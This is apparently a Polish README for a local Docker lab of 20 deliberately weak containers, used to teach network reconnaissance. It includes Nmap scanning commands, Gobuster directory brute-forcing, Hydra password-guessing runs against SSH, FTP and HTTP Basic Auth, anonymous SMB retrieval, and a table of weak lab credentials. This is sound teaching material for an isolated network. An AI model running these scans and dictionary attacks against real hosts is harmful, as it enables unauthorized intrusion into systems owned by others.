# Nmap Live-Action Lab (20 kontenerów)

Praktyczne środowisko *black-box* w Dockerze do prezentacji i nauki rekonesansu sieciowego (**Nmap**), identyfikacji usług, łamania słabych haseł (**Hydra**), wyszukiwania ukrytych katalogów (**Gobuster**) oraz podstawowej eksploatacji w izolowanej sieci `10.10.20.0/24`.

Wszystko działa lokalnie na jednym laptopie (bez zależności od uczelnianego Wi-Fi i problemów z AP Isolation).

---

## 1. Architektura

- **Host:** Windows 11 + Docker Desktop (backend WSL 2) + Ubuntu (WSL 2)
- **Sieć labowa:** `nmap_lab_net` (`10.10.20.0/24`, izolowany bridge)
- **Maszyna atakująca:** kontener `my-kali-lab` (Kali Linux z zainstalowanymi narzędziami: `nmap`, `hydra`, `gobuster`, `iputils-ping`, `openssh-client`, `curl`, `ftp`, `smbclient`) wpięty bezpośrednio w `nmap_lab_net`
- **Cele:** 20 kontenerów z losowo przydzielanymi adresami IP przy każdym starcie (`odpowiedzi.txt` generuje się lokalnie i jest ignorowany przez Git)

### Wymagania wstępne
1. **Docker Desktop:** `Settings` → `Resources` → `WSL Integration` → włącz integrację z `Ubuntu` → `Apply & restart`.
2. **Uprawnienia Dockera w Ubuntu (WSL 2):**
   ```bash
   sudo usermod -aG docker $USER
   ```
   Następnie w PowerShellu:
   ```powershell
   wsl --terminate Ubuntu
   ```

---

## 2. Lista 20 usług (maszyn) w sieci `10.10.20.0/24`

| # | Kontener | Obraz | Port(y) | Opis / Dane dostępowe |
|---|----------|-------|---------|-----------------------|
| 1 | `lab-nginx-auth` | `nginx:alpine` | 80 | Portal firmowy, `robots.txt` i ukryty panel `/panel/` chroniony **HTTP Basic Auth** (`admin:admin123`) |
| 2 | `lab-apache` | `httpd:alpine` | 80 | Apache httpd (porównanie bannera `-sV`) |
| 3 | `lab-ssh` | `linuxserver/openssh-server` | 2222 | OpenSSH (`student:password123`) |
| 4 | `lab-ftp` | `fauria/vsftpd` | 21 | vsftpd (`admin:admin123`) |
| 5 | `lab-redis` | `redis:alpine` | 6379 | Redis bez autoryzacji |
| 6 | `lab-mariadb` | `mariadb:10` | 3306 | MariaDB (`root:root123`) |
| 7 | `lab-postgres` | `postgres:alpine` | 5432 | PostgreSQL (`postgres:postgres123`) |
| 8 | `lab-samba` | `dperson/samba` | 139, 445 | Samba / SMB (udział `public`) |
| 9 | `lab-mail` | `axllent/mailpit` | 1025, 8025 | Mailpit (SMTP + Web UI) |
| 10 | `lab-altweb` | `nginx:alpine` | 8080 | Nginx na niestandardowym porcie (pod `-p-`) |
| 11 | `lab-dvwa` | `ghcr.io/digininja/dvwa:latest` | 80 | Damn Vulnerable Web Application (`admin:password`) |
| 12 | `lab-juiceshop` | `bkimminich/juice-shop` | 3000 | OWASP Juice Shop |
| 13 | `lab-caddy` | `caddy:alpine` | 80 | Caddy httpd (porównanie bannera `-sV`) |
| 14 | `lab-tomcat` | `tomcat:9-jre11-temurin-jammy` | 8080 | Apache Tomcat 9 |
| 15 | `lab-mongo` | `mongo:7` | 27017 | MongoDB 7 |
| 16 | `lab-memcached` | `memcached:alpine` | 11211 | Memcached bez autoryzacji |
| 17 | `lab-nginx-8443` | `nginx:alpine` | 8443 | Nginx na niestandardowym porcie |
| 18 | `lab-nginx-9000` | `nginx:alpine` | 9000 | Nginx na niestandardowym porcie |
| 19 | `lab-ssh-2` | `linuxserver/openssh-server` | 2222 | Druga instancja OpenSSH (`dev:qwerty`) |
| 20 | `lab-ftp-2` | `fauria/vsftpd` | 21 | Druga instancja vsftpd (`backup:123456`) |

---

## 3. Przygotowanie środowiska

### Start laboratorium
```bash
chmod +x setup_lab.sh cleanup_lab.sh
sudo ./setup_lab.sh
sudo docker ps
```
> Po pierwszym uruchomieniu (z pobieraniem obrazów) proces może zająć kilka minut. Przy kolejnych startach wszystkie 20 kontenerów wstaje w kilkanaście sekund (cięższe usługi jak MariaDB, PostgreSQL czy Juice Shop mogą potrzebować jeszcze ~30 sekund na inicjalizację).

### Zbudowanie obrazu atakującego (`my-kali-lab`) – jednorazowo
```bash
sudo docker run -it --name kali-attacker --net nmap_lab_net -v "$(pwd)":/work kalilinux/kali-rolling bash
```
W środku kontenera:
```bash
apt update && apt install -y nmap hydra gobuster iputils-ping openssh-client curl ftp smbclient
exit
```
Zapisanie gotowego obrazu lokalnie:
```bash
sudo docker commit kali-attacker my-kali-lab
sudo docker rm kali-attacker
```

---

## 4. Scenariusz Live-Action na zajęcia

### Krok 0: Uruchomienie kontenera Kaliego
```bash
sudo docker run --rm -it --name kali-attacker --net nmap_lab_net -v "$(pwd)":/work my-kali-lab bash
cd /work
```
*Jeśli nazwa `kali-attacker` jest już zajęta:*
```bash
sudo docker rm -f kali-attacker && sudo docker run --rm -it --name kali-attacker --net nmap_lab_net -v "$(pwd)":/work my-kali-lab bash
cd /work
```

### Krok 1: Host Discovery (odkrywanie maszyn w sieci)
```bash
nmap -sn -n 10.10.20.0/24
```
*(Flaga `-n` wyłącza rozwiązywanie nazw DNS kontenerów – pełny scenariusz black-box.)*

### Krok 2: Szybkie skanowanie otwartych portów
```bash
nmap -sS -T4 --open -n 10.10.20.0/24
```

### Krok 3: Fingerprinting wersji, skrypty NSE i eksport raportu
```bash
nmap -sV -sC --open 10.10.20.0/24 -oA raport_20_maszyn
```
Eksport zapisuje wyniki do trzech plików: `.nmap`, `.xml`, `.gnmap`.

### Krok 4: Ukryte katalogi + realne logowanie HTTP Basic Auth (`gobuster` + `hydra` + `curl`)
```bash
# 1. Znalezienie ukrytego katalogu /panel/
gobuster dir -u http://<IP_NGINX_AUTH> -w katalogi.txt

# 2. Potwierdzenie, że panel wymaga autoryzacji (401 Unauthorized)
curl -i http://<IP_NGINX_AUTH>/panel/

# 3. Złamanie hasła HTTP Basic Auth słownikiem
hydra -l admin -P slownik.txt <IP_NGINX_AUTH> http-get /panel/

# 4. Zalogowanie się do panelu i odczyt flagi
curl -u admin:admin123 http://<IP_NGINX_AUTH>/panel/
```

### Krok 5: Atak słownikowy na SSH i FTP (`hydra`)
```bash
# SSH (port 2222)
hydra -l student -P slownik.txt -s 2222 ssh://<IP_SSH> -t 4
ssh student@<IP_SSH> -p 2222

# FTP (port 21)
hydra -l admin -P slownik.txt ftp://<IP_FTP> -t 4
ftp <IP_FTP>
```

### Krok 6: Skrypty NSE i usługi bez autoryzacji
```bash
# Redis bez hasła
nmap -p 6379 --script=redis-info <IP_REDIS>

# Robots.txt i porównanie serwerów WWW (Nginx vs Apache vs Caddy)
nmap -p 80 --script=http-title,http-server-header,http-robots.txt <IP_NGINX_AUTH> <IP_APACHE> <IP_CADDY>

# Samba (pobranie pliku bez hasła)
smbclient //<IP_SAMBA>/public -N -c "ls; get info.txt -"
```

### Krok 7: Skanowanie niestandardowych portów (`-p-`)
```bash
nmap -p- -T4 --open <IP_ALTWEB>
nmap -p- -T4 --open <IP_NGINX_8443>
nmap -p 1025,8025 -sV <IP_MAIL>
```

### Krok 8: Podgląd aplikacji webowych w przeglądarce (`socat`)
Ponieważ sieć `10.10.20.0/24` jest odizolowana, wybraną usługę można wystawić lokalnie na czas pokazu i otworzyć w zwykłej przeglądarce (np. Brave, Chrome, Firefox – przez `http://`, nie `https://`):

```bash
# OWASP Juice Shop -> [http://127.0.0.1:3000](http://127.0.0.1:3000)
sudo docker run --rm --net nmap_lab_net -p 127.0.0.1:3000:3000 alpine/socat TCP-LISTEN:3000,fork TCP:<IP_JUICESHOP>:3000

# Panel HTTP Basic Auth -> [http://127.0.0.1:8088/panel/](http://127.0.0.1:8088/panel/)
sudo docker run --rm --net nmap_lab_net -p 127.0.0.1:8088:8088 alpine/socat TCP-LISTEN:8088,fork TCP:<IP_NGINX_AUTH>:80
```
Aby zakończyć przekierowanie, wciśnij `Ctrl+C` w oknie z `socat`.

### Krok 9: Sprzątanie po prezentacji
```bash
exit
sudo ./cleanup_lab.sh
```

---

## Uwaga
Środowisko jest przeznaczone wyłącznie do celów edukacyjnych i testów w izolowanej sieci lokalnej.
